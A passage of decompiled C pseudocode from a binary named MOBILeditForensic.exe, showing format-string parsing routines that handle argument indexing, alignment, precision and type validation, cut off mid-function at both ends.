  undefined8 uStack_20;
  undefined8 local_18;
  
  if ((5 < (byte)((char)param_1[3] - 1U)) && ((char)param_1[3] != '\n')) {
    uVar1 = *(ulonglong *)(param_1[1] + 0x18);
    if (-1 < (longlong)uVar1) {
      *(ulonglong *)(param_1[1] + 0x18) = uVar1 + 1;
      FUN_140426600((char *)&local_48,param_1[2],uVar1);
      local_28 = local_48;
      uStack_20 = uStack_40;
      local_18 = local_38;
      uVar2 = FUN_1404267d0(&local_28);
      *(undefined4 *)(*param_1 + 4) = uVar2;
      return;
    }
                    // WARNING: Subroutine does not return
    FUN_14043e170("Can not switch from manual to automatic indexing");
  }
                    // WARNING: Subroutine does not return
  FUN_14043e170("Precision not allowed for this argument type.");
}


/* [VA: 0x140428310 | MOBILeditForensic.exe.c:684077] */
void FUN_140428310(longlong *param_1)

{
  ulonglong uVar1;
  undefined4 uVar2;
  undefined8 local_48;
  undefined8 uStack_40;
  undefined8 local_38;
  undefined8 local_28;
  undefined8 uStack_20;
  undefined8 local_18;
  
  uVar1 = *(ulonglong *)(param_1[1] + 0x18);
  if (-1 < (longlong)uVar1) {
    *(ulonglong *)(param_1[1] + 0x18) = uVar1 + 1;
    FUN_140426600((char *)&local_48,param_1[2],uVar1);
    local_28 = local_48;
    uStack_20 = uStack_40;
    local_18 = local_38;
    uVar2 = FUN_1404267d0(&local_28);
    *(undefined4 *)(*param_1 + 4) = uVar2;
    return;
  }
                    // WARNING: Subroutine does not return
  FUN_14043e170("Can not switch from manual to automatic indexing");
}


/* [VA: 0x140428380 | MOBILeditForensic.exe.c:684106] */
void FUN_140428380(longlong *param_1,ulonglong param_2)

{
  undefined4 uVar1;
  undefined8 local_48;
  undefined8 uStack_40;
  undefined8 local_38;
  undefined8 local_28;
  undefined8 uStack_20;
  undefined8 local_18;
  
  if ((5 < (byte)((char)param_1[3] - 1U)) && ((char)param_1[3] != '\n')) {
    if (*(longlong *)(param_1[1] + 0x18) < 1) {
      *(undefined8 *)(param_1[1] + 0x18) = 0xffffffffffffffff;
      FUN_140426600((char *)&local_48,param_1[2],param_2);
      local_28 = local_48;
      uStack_20 = uStack_40;
      local_18 = local_38;
      uVar1 = FUN_1404267d0(&local_28);
      *(undefined4 *)(*param_1 + 4) = uVar1;
      return;
    }
                    // WARNING: Subroutine does not return
    FUN_14043e170("Can not switch from automatic to manual indexing");
  }
                    // WARNING: Subroutine does not return
  FUN_14043e170("Precision not allowed for this argument type.");
}


/* [VA: 0x140428410 | MOBILeditForensic.exe.c:684137] */
void FUN_140428410(longlong *param_1,ulonglong param_2)

{
  undefined4 uVar1;
  undefined8 local_48;
  undefined8 uStack_40;
  undefined8 local_38;
  undefined8 local_28;
  undefined8 uStack_20;
  undefined8 local_18;
  
  if (*(longlong *)(param_1[1] + 0x18) < 1) {
    *(undefined8 *)(param_1[1] + 0x18) = 0xffffffffffffffff;
    FUN_140426600((char *)&local_48,param_1[2],param_2);
    local_28 = local_48;
    uStack_20 = uStack_40;
    local_18 = local_38;
    uVar1 = FUN_1404267d0(&local_28);
    *(undefined4 *)(*param_1 + 4) = uVar1;
    return;
  }
                    // WARNING: Subroutine does not return
  FUN_14043e170("Can not switch from automatic to manual indexing");
}


/* [VA: 0x140428480 | MOBILeditForensic.exe.c:684164] */
void FUN_140428480(undefined8 *param_1)

{
  ulonglong uVar1;
  undefined4 uVar2;
  undefined8 local_48;
  undefined8 uStack_40;
  undefined8 local_38;
  undefined8 local_28;
  undefined8 uStack_20;
  undefined8 local_18;
  
  uVar1 = *(ulonglong *)(param_1[1] + 0x18);
  if (-1 < (longlong)uVar1) {
    *(ulonglong *)(param_1[1] + 0x18) = uVar1 + 1;
    FUN_140426600((char *)&local_48,param_1[2],uVar1);
    local_28 = local_48;
    uStack_20 = uStack_40;
    local_18 = local_38;
    uVar2 = FUN_140426960(&local_28);
    *(undefined4 *)*param_1 = uVar2;
    return;
  }
                    // WARNING: Subroutine does not return
  FUN_14043e170("Can not switch from manual to automatic indexing");
}


/* [VA: 0x1404284f0 | MOBILeditForensic.exe.c:684193] */
void FUN_1404284f0(undefined8 *param_1,ulonglong param_2)

{
  undefined4 uVar1;
  undefined8 local_48;
  undefined8 uStack_40;
  undefined8 local_38;
  undefined8 local_28;
  undefined8 uStack_20;
  undefined8 local_18;
  
  if (*(longlong *)(param_1[1] + 0x18) < 1) {
    *(undefined8 *)(param_1[1] + 0x18) = 0xffffffffffffffff;
    FUN_140426600((char *)&local_48,param_1[2],param_2);
    local_28 = local_48;
    uStack_20 = uStack_40;
    local_18 = local_38;
    uVar1 = FUN_140426960(&local_28);
    *(undefined4 *)*param_1 = uVar1;
    return;
  }
                    // WARNING: Subroutine does not return
  FUN_14043e170("Can not switch from automatic to manual indexing");
}


/* [VA: 0x140428560 | MOBILeditForensic.exe.c:684220] */
void FUN_140428560(longlong *param_1,char param_2)

{
  int iVar1;
  
  if (param_2 < '\0') {
                    // WARNING: Subroutine does not return
    FUN_14043e170("Invalid type specification.");
  }
  iVar1 = 0;
  switch(param_2) {
  case '\0':
    break;
  default:
                    // WARNING: Subroutine does not return
    FUN_14043e170("Invalid presentation type specifier");
  case 'A':
  case 'E':
  case 'F':
  case 'G':
  case 'a':
  case 'e':
  case 'f':
  case 'g':
    iVar1 = 2;
    break;
  case 'B':
  case 'X':
  case 'b':
  case 'd':
  case 'o':
  case 'x':
    iVar1 = 1;
    break;
  case 'P':
  case 'p':
    iVar1 = 4;
    break;
  case 'c':
    iVar1 = 5;
    break;
  case 's':
    iVar1 = 3;
  }
  switch((char)param_1[3]) {
  case '\x01':
  case '\x02':
  case '\x03':
  case '\x04':
    if (iVar1 == 0) {
      iVar1 = 1;
    }
    else if ((iVar1 != 1) && (iVar1 != 5)) {
                    // WARNING: Subroutine does not return
      FUN_14043e170("Invalid presentation type for integer");
    }
    break;
  case '\x05':
    if (iVar1 != 0) {
      if ((iVar1 != 3) && (iVar1 != 1)) {
                    // WARNING: Subroutine does not return
        FUN_14043e170("Invalid presentation type for bool");
      }
      break;
    }
    goto LAB_14042867e;
  case '\x06':
    if (iVar1 == 0) {
      iVar1 = 5;
    }
    else if ((iVar1 != 5) && (iVar1 != 1)) {
                    // WARNING: Subroutine does not return
      FUN_14043e170("Invalid presentation type for char");
    }
    break;
  case '\a':
  case '\b':
  case '\t':
    if (iVar1 == 0) {
      iVar1 = 2;
    }
    else if (iVar1 != 2) {
                    // WARNING: Subroutine does not return
      FUN_14043e170("Invalid presentation type for floating-point");
    }
    break;
  case '\n':
    if (iVar1 == 0) {
      iVar1 = 4;
    }
    else if (iVar1 != 4) {
                    // WARNING: Subroutine does not return
      FUN_14043e170("Invalid presentation type for pointer");
    }
    break;
  case '\v':
  case '\f':
    if (iVar1 != 0) {
      if (iVar1 != 3) {
                    // WARNING: Subroutine does not return
        FUN_14043e170("Invalid presentation type for string");
      }
      break;
    }
LAB_14042867e:
    iVar1 = 3;
  }
  if (((*(char *)((longlong)param_1 + 0x19) != '\0') && (iVar1 != 1)) && (iVar1 != 2)) {
                    // WARNING: Subroutine does not return
    FUN_14043e170("Hash/sign modifier requires an arithmetic presentation type");
  }
  if (((*(char *)((longlong)param_1 + 0x1a) != '\0') && (iVar1 != 1)) &&
     ((iVar1 != 2 && (iVar1 != 4)))) {
                    // WARNING: Subroutine does not return
    FUN_14043e170("Zero modifier requires an arithmetic or pointer presentation type");
  }
  *(char *)(*param_1 + 8) = param_2;
  return;
}


/* [VA: 0x140428810 | MOBILeditForensic.exe.c:684342] */
byte * FUN_140428810(byte *param_1,byte *param_2,longlong *param_3)

{
  void *_Dst;
  byte bVar1;
  longlong lVar2;
  int iVar3;
  longlong *plVar4;
  byte *pbVar5;
  undefined1 uVar6;
  ulonglong _Size;
  bool bVar7;
  uint local_res20 [2];
  longlong local_38 [2];
  
  plVar4 = FUN_14043b2c0(local_38,param_1,param_2,local_res20);
  if (((char)(int)plVar4[1] == '\0') || (iVar3 = (int)*plVar4 - (int)param_1, iVar3 < 0)) {
                    // WARNING: Subroutine does not return
    FUN_14043e170("Invalid format string.");
  }
  pbVar5 = param_1 + iVar3;
  if (param_1 + iVar3 == param_2) {
    pbVar5 = param_1;
  }
  do {
    bVar1 = *pbVar5;
    if (bVar1 == 0x3c) {
      uVar6 = 1;
LAB_140428896:
      if (pbVar5 != param_1) {
        if (*param_1 == 0x7b) {
                    // WARNING: Subroutine does not return
          FUN_14043e170("invalid fill character \'{\'");
        }
        _Size = (longlong)pbVar5 - (longlong)param_1;
        if (4 < _Size) {
                    // WARNING: Subroutine does not return
          FUN_14043e170("Invalid fill (too long).");
        }
        lVar2 = *param_3;
        memmove((void *)(lVar2 + 0xf),param_1,_Size);
        _Dst = (void *)(_Size + lVar2 + 0xf);
        memset(_Dst,0,(*param_3 + 0x13) - (longlong)_Dst);
        *(char *)(*param_3 + 0xe) = (char)_Size;
        param_1 = pbVar5;
      }
      *(undefined1 *)(*param_3 + 9) = uVar6;
      return param_1 + 1;
    }
    if (bVar1 == 0x3e) {
      uVar6 = 2;
      goto LAB_140428896;
    }
    if (bVar1 == 0x5e) {
      uVar6 = 3;
      goto LAB_140428896;
    }
    bVar7 = pbVar5 == param_1;
    pbVar5 = param_1;
    if (bVar7) {
      return param_1;
    }
  } while( true );
}


/* [VA: 0x140428950 | MOBILeditForensic.exe.c:684409] */
char * FUN_140428950(char *param_1,char *param_2,longlong *param_3)

{
  char cVar1;
  longlong lVar2;
  uint uVar3;
  ulonglong uVar4;
  
  cVar1 = *param_1;
  if ((cVar1 == '}') || (cVar1 == ':')) {
    lVar2 = *(longlong *)(*param_3 + 0x18);
    if (-1 < lVar2) {
      *(longlong *)(*param_3 + 0x18) = lVar2 + 1;
      param_3[1] = lVar2;
      return param_1;
    }
                    // WARNING: Subroutine does not return
    FUN_14043e170("Can not switch from manual to automatic indexing");
  }
  if ((byte)(cVar1 - 0x30U) < 10) {
    uVar4 = 0;
    if (cVar1 == '0') {
      param_1 = param_1 + 1;
    }
    else {
      do {
        if (0xccccccc < (uint)uVar4) goto LAB_140428a16;
        cVar1 = *param_1;
        param_1 = param_1 + 1;
        uVar3 = ((int)cVar1 + (uint)uVar4 * 10) - 0x30;
        uVar4 = (ulonglong)uVar3;
      } while (((param_1 != param_2) && ('/' < *param_1)) && (*param_1 < ':'));
      if (0x7fffffff < uVar3) {
LAB_140428a16:
                    // WARNING: Subroutine does not return
        FUN_14043e170("Number is too big");
      }
    }
    if ((param_1 != param_2) && ((*param_1 == '}' || (*param_1 == ':')))) {
      if (*(longlong *)(*param_3 + 0x18) < 1) {
        *(undefined8 *)(*param_3 + 0x18) = 0xffffffffffffffff;
        param_3[1] = uVar4;
        return param_1;
      }
                    // WARNING: Subroutine does not return
      FUN_14043e170("Can not switch from automatic to manual indexing");
    }
  }
                    // WARNING: Subroutine does not return
  FUN_14043e170("Invalid format string.");
}


/* [VA: 0x140428a40 | MOBILeditForensic.exe.c:684463] */
char * FUN_140428a40(char *param_1,char *param_2,longlong *param_3)

{
  char cVar1;
  ulonglong uVar2;
  uint uVar3;
  undefined4 uVar4;
  undefined8 *puVar5;
  longlong *plVar6;
  undefined8 local_48;
  undefined8 uStack_40;
  undefined8 local_38;
  undefined8 local_28;
  undefined8 uStack_20;
  undefined8 local_18;
  
  cVar1 = *param_1;
  if ((cVar1 == '}') || (cVar1 == ':')) {
    plVar6 = (longlong *)*param_3;
    if (((byte)((char)plVar6[3] - 1U) < 6) || ((char)plVar6[3] == '\n')) {
LAB_140428b9d:
                    // WARNING: Subroutine does not return
      FUN_14043e170("Precision not allowed for this argument type.");
    }
    uVar2 = *(ulonglong *)(plVar6[1] + 0x18);
    if ((longlong)uVar2 < 0) {
                    // WARNING: Subroutine does not return
      FUN_14043e170("Can not switch from manual to automatic indexing");
    }
    *(ulonglong *)(plVar6[1] + 0x18) = uVar2 + 1;
    FUN_140426600((char *)&local_28,plVar6[2],uVar2);
    puVar5 = &local_48;
LAB_140428b31:
    local_48 = local_28;
    uStack_40 = uStack_20;
    local_38 = local_18;
    uVar4 = FUN_1404267d0(puVar5);
    *(undefined4 *)(*plVar6 + 4) = uVar4;
    return param_1;
  }
  if ((byte)(cVar1 - 0x30U) < 10) {
    uVar3 = 0;
    if (cVar1 == '0') {
      param_1 = param_1 + 1;
    }
    else {
      do {
        if (0xccccccc < uVar3) goto LAB_140428bb7;
        cVar1 = *param_1;
        param_1 = param_1 + 1;
        uVar3 = ((int)cVar1 + uVar3 * 10) - 0x30;
      } while (((param_1 != param_2) && ('/' < *param_1)) && (*param_1 < ':'));
      if (0x7fffffff < uVar3) {
LAB_140428bb7:
                    // WARNING: Subroutine does not return
        FUN_14043e170("Number is too big");
      }
    }
    if ((param_1 != param_2) && ((*param_1 == '}' || (*param_1 == ':')))) {
      plVar6 = (longlong *)*param_3;
      if (((byte)((char)plVar6[3] - 1U) < 6) || ((char)plVar6[3] == '\n')) goto LAB_140428b9d;
      if (0 < *(longlong *)(plVar6[1] + 0x18)) {
                    // WARNING: Subroutine does not return
        FUN_14043e170("Can not switch from automatic to manual indexing");
      }
      *(undefined8 *)(plVar6[1] + 0x18) = 0xffffffffffffffff;
      FUN_140426600((char *)&local_48,plVar6[2],(ulonglong)uVar3);
      puVar5 = &local_28;
      local_28 = local_48;
      uStack_20 = uStack_40;
      local_18 = local_38;
      goto LAB_140428b31;
    }
  }
                    // WARNING: Subroutine does not return
  FUN_14043e170("Invalid format string.");
}


/* [VA: 0x140428be0 | MOBILeditForensic.exe.c:684543] */
char * FUN_140428be0(char *param_1,char *param_2,longlong *param_3)

{
  char cVar1;
  ulonglong uVar2;
  uint uVar3;
  undefined4 uVar4;
  undefined8 *puVar5;
  undefined8 *puVar6;
  undefined8 local_48;
  undefined8 uStack_40;
  undefined8 local_38;
  undefined8 local_28;
  undefined8 uStack_20;
  undefined8 local_18;
  
  cVar1 = *param_1;
  if ((cVar1 == '}') || (cVar1 == ':')) {
    puVar6 = (undefined8 *)*param_3;
    uVar2 = *(ulonglong *)(puVar6[1] + 0x18);
    if ((longlong)uVar2 < 0) {
                    // WARNING: Subroutine does not return
      FUN_14043e170("Can not switch from manual to automatic indexing");
    }
    *(ulonglong *)(puVar6[1] + 0x18) = uVar2 + 1;
    FUN_140426600((char *)&local_28,puVar6[2],uVar2);
    puVar5 = &local_48;
LAB_140428cfa:
    local_48 = local_28;
    uStack_40 = uStack_20;
    local_38 = local_18;
    uVar4 = FUN_140426960(puVar5);
    *(undefined4 *)*puVar6 = uVar4;
    return param_1;
  }
  if ((byte)(cVar1 - 0x30U) < 10) {
    uVar3 = 0;
    if (cVar1 == '0') {
      param_1 = param_1 + 1;
    }
    else {
      do {
        if (0xccccccc < uVar3) goto LAB_140428d1f;
        cVar1 = *param_1;
        param_1 = param_1 + 1;
        uVar3 = ((int)cVar1 + uVar3 * 10) - 0x30;
      } while (((param_1 != param_2) && ('/' < *param_1)) && (*param_1 < ':'));
      if (0x7fffffff < uVar3) {
LAB_140428d1f:
                    // WARNING: Subroutine does not return
        FUN_14043e170("Number is too big");
      }
    }
    if ((param_1 != param_2) && ((*param_1 == '}' || (*param_1 == ':')))) {
      puVar6 = (undefined8 *)*param_3;
      if (0 < *(longlong *)(puVar6[1] + 0x18)) {
                    // WARNING: Subroutine does not return
        FUN_14043e170("Can not switch from automatic to manual indexing");
      }
      *(undefined8 *)(puVar6[1] + 0x18) = 0xffffffffffffffff;
      FUN_140426600((char *)&local_48,puVar6[2],(ulonglong)uVar3);
      puVar5 = &local_28;
      local_28 = local_48;
      uStack_20 = uStack_40;
      local_18 = local_38;
      goto LAB_140428cfa;
    }
  }
                    // WARNING: Subroutine does not return
  FUN_14043e170("Invalid format string.");
}


/* [VA: 0x140428d50 | MOBILeditForensic.exe.c:684617] */
byte * FUN_140428d50(byte *param_1,byte *param_2,longlong *param_3)

{
  void *_Dst;
  longlong lVar1;
  int iVar2;
  longlong *plVar3;
  byte *pbVar4;
  byte bVar5;
  uint uVar6;
  undefined1 uVar7;
  ulonglong _Size;
  bool bVar8;
  longlong *local_res8;
  longlong local_38 [2];
  
  if ((param_1 == param_2) || (*param_1 == 0x7d)) {
    return param_1;
  }
  plVar3 = FUN_14043b2c0(local_38,param_1,param_2,(uint *)&local_res8);
  if (((char)(int)plVar3[1] == '\0') || (iVar2 = (int)*plVar3 - (int)param_1, iVar2 < 0))
  goto LAB_140429072;
  pbVar4 = param_1;
  if (param_1 + iVar2 != param_2) {
    pbVar4 = param_1 + iVar2;
  }
  do {
    bVar5 = *pbVar4;
    if (bVar5 == 0x3c) {
      uVar7 = 1;
LAB_140428def:
      if (pbVar4 != param_1) {
        if (*param_1 == 0x7b) {
                    // WARNING: Subroutine does not return
          FUN_14043e170("invalid fill character \'{\'");
        }
        _Size = (longlong)pbVar4 - (longlong)param_1;
        if (4 < _Size) {
                    // WARNING: Subroutine does not return
          FUN_14043e170("Invalid fill (too long).");
        }
        lVar1 = *param_3;
        memmove((void *)(lVar1 + 0xf),param_1,_Size);
        _Dst = (void *)(lVar1 + 0xf + _Size);
        memset(_Dst,0,(*param_3 + 0x13) - (longlong)_Dst);
        *(char *)(*param_3 + 0xe) = (char)_Size;
        param_1 = pbVar4;
      }
      param_1 = param_1 + 1;
      *(undefined1 *)(*param_3 + 9) = uVar7;
      break;
    }
    if (bVar5 == 0x3e) {
      uVar7 = 2;
      goto LAB_140428def;
    }
    if (bVar5 == 0x5e) {
      uVar7 = 3;
      goto LAB_140428def;
    }
    bVar8 = pbVar4 != param_1;
    pbVar4 = param_1;
  } while (bVar8);
  if (param_1 == param_2) {
    return param_1;
  }
  bVar5 = *param_1;
  if (bVar5 == 0x20) {
    *(undefined1 *)((longlong)param_3 + 0x19) = 1;
    if (8 < (byte)((char)param_3[3] - 1U)) goto LAB_1404290cd;
    *(undefined1 *)(*param_3 + 10) = 3;
LAB_140428ebc:
    param_1 = param_1 + 1;
  }
  else {
    if (bVar5 == 0x2b) {
      *(undefined1 *)((longlong)param_3 + 0x19) = 1;
      if (8 < (byte)((char)param_3[3] - 1U)) goto LAB_1404290cd;
      *(undefined1 *)(*param_3 + 10) = 1;
      goto LAB_140428ebc;
    }
    if (bVar5 == 0x2d) {
      *(undefined1 *)((longlong)param_3 + 0x19) = 1;
      if (8 < (byte)((char)param_3[3] - 1U)) goto LAB_1404290cd;
      *(undefined1 *)(*param_3 + 10) = 2;
      goto LAB_140428ebc;
    }
  }
  if (param_1 != param_2) {
    if (*param_1 == 0x23) {
      *(undefined1 *)((longlong)param_3 + 0x19) = 1;
      if (8 < (byte)((char)param_3[3] - 1U)) goto LAB_1404290cd;
      param_1 = param_1 + 1;
      *(undefined1 *)(*param_3 + 0xb) = 1;
      if (param_1 == param_2) {
        return param_1;
      }
    }
    if (*param_1 == 0x30) {
      *(undefined1 *)((longlong)param_3 + 0x1a) = 1;
      if ((8 < (byte)((char)param_3[3] - 1U)) && ((char)param_3[3] != '\n')) {
                    // WARNING: Subroutine does not return
        FUN_14043e170("Format specifier requires numeric or pointer argument.");
      }
      param_1 = param_1 + 1;
      *(undefined1 *)(*param_3 + 0xd) = 1;
      if (param_1 == param_2) {
        return param_1;
      }
    }
    param_1 = (byte *)FUN_140429640((char *)param_1,(char *)param_2,param_3);
    if (param_1 != param_2) {
      pbVar4 = param_1;
      if (*param_1 == 0x2e) {
        pbVar4 = param_1 + 1;
        if (pbVar4 == param_2) {
LAB_1404290c0:
                    // WARNING: Subroutine does not return
          FUN_14043e170("Missing precision specifier.");
        }
        if ((byte)(*pbVar4 - 0x30) < 10) {
          uVar6 = 0;
          do {
            if (0xccccccc < uVar6) goto LAB_1404290b3;
            bVar5 = *pbVar4;
            pbVar4 = pbVar4 + 1;
            uVar6 = (int)(char)bVar5 + (uVar6 * 5 + -0x18) * 2;
          } while (((pbVar4 != param_2) && ('/' < (char)*pbVar4)) && ((char)*pbVar4 < ':'));
          if (0x7fffffff < uVar6) {
LAB_1404290b3:
                    // WARNING: Subroutine does not return
            FUN_14043e170("Number is too big");
          }
          if (((byte)((char)param_3[3] - 1U) < 6) || ((char)param_3[3] == '\n')) {
                    // WARNING: Subroutine does not return
            FUN_14043e170("Precision not allowed for this argument type.");
          }
          *(uint *)(*param_3 + 4) = uVar6;
        }
        else {
          if (*pbVar4 != 0x7b) goto LAB_1404290c0;
          if (((param_1 + 2 == param_2) ||
              (local_res8 = param_3,
              pbVar4 = (byte *)FUN_140428a40((char *)(param_1 + 2),(char *)param_2,
                                             (longlong *)&local_res8), pbVar4 == param_2)) ||
             (*pbVar4 != 0x7d)) {
LAB_140429072:
                    // WARNING: Subroutine does not return
            FUN_14043e170("Invalid format string.");
          }
          pbVar4 = pbVar4 + 1;
        }
        if (pbVar4 == param_2) {
          return pbVar4;
        }
      }
      if (*pbVar4 == 0x4c) {
        if (8 < (byte)((char)param_3[3] - 1U)) {
LAB_1404290cd:
                    // WARNING: Subroutine does not return
          FUN_14043e170("Format specifier requires numeric argument.");
        }
        pbVar4 = pbVar4 + 1;
        *(undefined1 *)(*param_3 + 0xc) = 1;
        if (pbVar4 == param_2) {
          return pbVar4;
        }
      }
      bVar5 = *pbVar4;
      param_1 = pbVar4 + 1;
      if (bVar5 == 0x7d) {
        bVar5 = 0;
        param_1 = pbVar4;
      }
      FUN_140428560(param_3,bVar5);
    }
  }
  return param_1;
}


/* [VA: 0x1404290e0 | MOBILeditForensic.exe.c:684799] */
void FUN_1404290e0(longlong *param_1,longlong *param_2)

{
  undefined1 (*pauVar1) [32];
  undefined1 uVar2;
  undefined8 *puVar3;
  undefined1 (*pauVar4) [32];
  undefined1 (*pauVar5) [32];
  undefined1 (*pauVar6) [32];
  undefined1 (*pauVar7) [32];
  
  pauVar6 = (undefined1 (*) [32])*param_1;
  pauVar7 = (undefined1 (*) [32])(*pauVar6 + param_1[1]);
  do {
    if (pauVar6 == pauVar7) {
      return;
    }
    pauVar4 = pauVar6;
    if ((*pauVar6)[0] != '{') {
      pauVar4 = thunk_FUN_140e20440(pauVar6,pauVar7,0x7b);
      while( true ) {
        pauVar5 = thunk_FUN_140e20440(pauVar6,pauVar4,0x7d);
        if (pauVar5 == pauVar4) break;
        pauVar1 = (undefined1 (*) [32])(*pauVar5 + 1);
        if ((pauVar1 == pauVar4) || ((*pauVar1)[0] != '}')) {
                    // WARNING: Subroutine does not return
          FUN_14043e170("Unmatched \'}\' in format string.");
        }
        puVar3 = (undefined8 *)param_2[4];
        for (; pauVar6 != pauVar1; pauVar6 = (undefined1 (*) [32])(*pauVar6 + 1)) {
          uVar2 = (*pauVar6)[0];
          if ((ulonglong)puVar3[3] < puVar3[2] + 1) {
            (**(code **)*puVar3)(puVar3);
          }
          *(undefined1 *)(puVar3[2] + puVar3[1]) = uVar2;
          puVar3[2] = puVar3[2] + 1;
        }
        param_2[4] = (longlong)puVar3;
        pauVar6 = (undefined1 (*) [32])(*pauVar5 + 2);
      }
      puVar3 = (undefined8 *)param_2[4];
      for (; pauVar6 != pauVar4; pauVar6 = (undefined1 (*) [32])(*pauVar6 + 1)) {
        uVar2 = (*pauVar6)[0];
        if ((ulonglong)puVar3[3] < puVar3[2] + 1) {
          (**(code **)*puVar3)(puVar3);
        }
        *(undefined1 *)(puVar3[2] + puVar3[1]) = uVar2;
        puVar3[2] = puVar3[2] + 1;
      }
      param_2[4] = (longlong)puVar3;
      if (pauVar4 == pauVar7) {
        return;
      }
    }
    pauVar6 = (undefined1 (*) [32])FUN_140429410((longlong)pauVar4,(byte *)pauVar7,param_2);
  } while( true );
}


/* [VA: 0x140429260 | MOBILeditForensic.exe.c:684859] */
char * FUN_140429260(char *param_1,char *param_2,uint *param_3)

{
  char cVar1;
  uint uVar2;
  
  uVar2 = 0;
  do {
    if (0xccccccc < uVar2) goto LAB_1404292ac;
    cVar1 = *param_1;
    param_1 = param_1 + 1;
    uVar2 = ((int)cVar1 + uVar2 * 10) - 0x30;
  } while (((param_1 != param_2) && ('/' < *param_1)) && (*param_1 < ':'));
  if (uVar2 < 0x80000000) {
    *param_3 = uVar2;
    return param_1;
  }
LAB_1404292ac:
                    // WARNING: Subroutine does not return
  FUN_14043e170("Number is too big");
}


/* [VA: 0x1404292c0 | MOBILeditForensic.exe.c:684883] */
char * FUN_1404292c0(char *param_1,char *param_2,uint *param_3)

{
  char cVar1;
  uint uVar2;
  
  uVar2 = 0;
  *param_3 = 0;
  do {
    if (0xccccccc < uVar2) {
      *param_3 = 0x80000000;
      goto LAB_140429313;
    }
    cVar1 = *param_1;
    param_1 = param_1 + 1;
    uVar2 = ((int)cVar1 + uVar2 * 10) - 0x30;
    *param_3 = uVar2;
  } while (((param_1 != param_2) && ('/' < *param_1)) && (*param_1 < ':'));
  if (uVar2 < 0x80000000) {
    return param_1;
  }
LAB_140429313:
                    // WARNING: Subroutine does not return
  FUN_14043e170("Number is too big");
}


/* [VA: 0x140429320 | MOBILeditForensic.exe.c:684911] */
char * FUN_140429320(longlong param_1,char *param_2,longlong *param_3)

{
  char cVar1;
  uint uVar2;
  char *pcVar3;
  longlong *local_res8 [4];
  
  pcVar3 = (char *)(param_1 + 1);
  if (pcVar3 != param_2) {
    if ((byte)(*pcVar3 - 0x30U) < 10) {
      uVar2 = 0;
      do {
        if (0xccccccc < uVar2) goto LAB_1404293ea;
        cVar1 = *pcVar3;
        pcVar3 = pcVar3 + 1;
        uVar2 = (int)cVar1 + (uVar2 * 5 + -0x18) * 2;
      } while (((pcVar3 != param_2) && ('/' < *pcVar3)) && (*pcVar3 < ':'));
      if (uVar2 < 0x80000000) {
        if ((5 < (byte)((char)param_3[3] - 1U)) && ((char)param_3[3] != '\n')) {
          *(uint *)(*param_3 + 4) = uVar2;
          return pcVar3;
        }
                    // WARNING: Subroutine does not return
        FUN_14043e170("Precision not allowed for this argument type.");
      }
LAB_1404293ea:
                    // WARNING: Subroutine does not return
      FUN_14043e170("Number is too big");
    }
    if (*pcVar3 == '{') {
      if ((char *)(param_1 + 2) != param_2) {
        local_res8[0] = param_3;
        pcVar3 = FUN_140428a40((char *)(param_1 + 2),param_2,(longlong *)local_res8);
        if ((pcVar3 != param_2) && (*pcVar3 == '}')) {
          return pcVar3 + 1;
        }
      }
                    // WARNING: Subroutine does not return
      FUN_14043e170("Invalid format string.");
    }
  }
                    // WARNING: Subroutine does not return
  FUN_14043e170("Missing precision specifier.");
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140429410 | MOBILeditForensic.exe.c:684961] */
byte * FUN_140429410(longlong param_1,byte *param_2,longlong *param_3)

{
  longlong *plVar1;
  ulonglong uVar2;
  longlong lVar3;
  byte *pbVar4;
  undefined1 auStack_d8 [32];
  longlong *local_b8;
  ulonglong uStack_b0;
  code *local_a8;
  longlong *local_a0;
  longlong *plStack_98;
  longlong *local_90;
  longlong *local_88;
  longlong *plStack_80;
  longlong *local_78;
  char local_70;
  undefined2 local_6f;
  longlong *local_68;
  ulonglong uStack_60;
  code *local_58;
  undefined8 local_48;
  undefined4 local_40;
  undefined2 local_3c;
  undefined4 local_3a;
  undefined1 local_36;
  ulonglong local_30;
  
  local_30 = DAT_143526600 ^ (ulonglong)auStack_d8;
  pbVar4 = (byte *)(param_1 + 1);
  if (pbVar4 == param_2) {
                    // WARNING: Subroutine does not return
    FUN_14043e170("Invalid format string.");
  }
  if (*pbVar4 == 0x7d) {
    uVar2 = param_3[3];
    if ((longlong)uVar2 < 0) {
                    // WARNING: Subroutine does not return
      FUN_14043e170("Can not switch from manual to automatic indexing");
    }
    param_3[3] = uVar2 + 1;
    FUN_14043db20(param_3,uVar2,(longlong)pbVar4);
  }
  else {
    if (*pbVar4 == 0x7b) {
      FUN_14043dc10((longlong)param_3,pbVar4,(undefined1 *)(param_1 + 2));
      goto LAB_1404295cf;
    }
    uStack_b0 = 0xffffffffffffffff;
    local_b8 = param_3;
    pbVar4 = (byte *)FUN_140428950((char *)pbVar4,(char *)param_2,(longlong *)&local_b8);
    if (pbVar4 == param_2) {
LAB_14042960d:
                    // WARNING: Subroutine does not return
      FUN_14043e170("Missing \'}\' in format string.");
    }
    if (*pbVar4 == 0x7d) {
      FUN_14043db20(param_3,uStack_b0,(longlong)pbVar4);
      goto LAB_1404295cf;
    }
    if (*pbVar4 != 0x3a) goto LAB_14042960d;
    lVar3 = *param_3;
    pbVar4 = pbVar4 + 1;
    plVar1 = param_3 + 4;
    *param_3 = (longlong)pbVar4;
    param_3[1] = param_3[1] + (lVar3 - (longlong)pbVar4);
    FUN_140426600((char *)&local_b8,(longlong)plVar1,uStack_b0);
    if ((char)local_b8 == '\r') {
      (*local_a8)(param_3,plVar1,uStack_b0);
      pbVar4 = (byte *)*param_3;
      if (pbVar4 == param_2) goto LAB_140429600;
    }
    else {
      local_36 = 0;
      local_a0 = &local_48;
      local_48._0_4_ = 0;
      local_48._4_4_ = 0xffffffff;
      local_40 = 0;
      local_3c = 0;
      local_3a = 0x2001;
      local_70 = (char)local_b8;
      local_6f = 0;
      plStack_98 = param_3;
      local_90 = plVar1;
      local_88 = local_a0;
      plStack_80 = param_3;
      local_78 = plVar1;
      pbVar4 = FUN_140428d50(pbVar4,param_2,(longlong *)&local_88);
      if ((pbVar4 == param_2) || (*pbVar4 != 0x7d)) {
                    // WARNING: Subroutine does not return
        FUN_14043e170("Missing \'}\' in format string.");
      }
      plStack_98 = &local_48;
      local_68 = local_b8;
      uStack_60 = uStack_b0;
      local_58 = local_a8;
      local_a0 = plVar1;
      FUN_14042a900((undefined1 *)&local_68,(longlong *)&local_b8,(longlong *)&local_a0);
      *plVar1 = (longlong)local_b8;
    }
    if (*pbVar4 != 0x7d) {
LAB_140429600:
                    // WARNING: Subroutine does not return
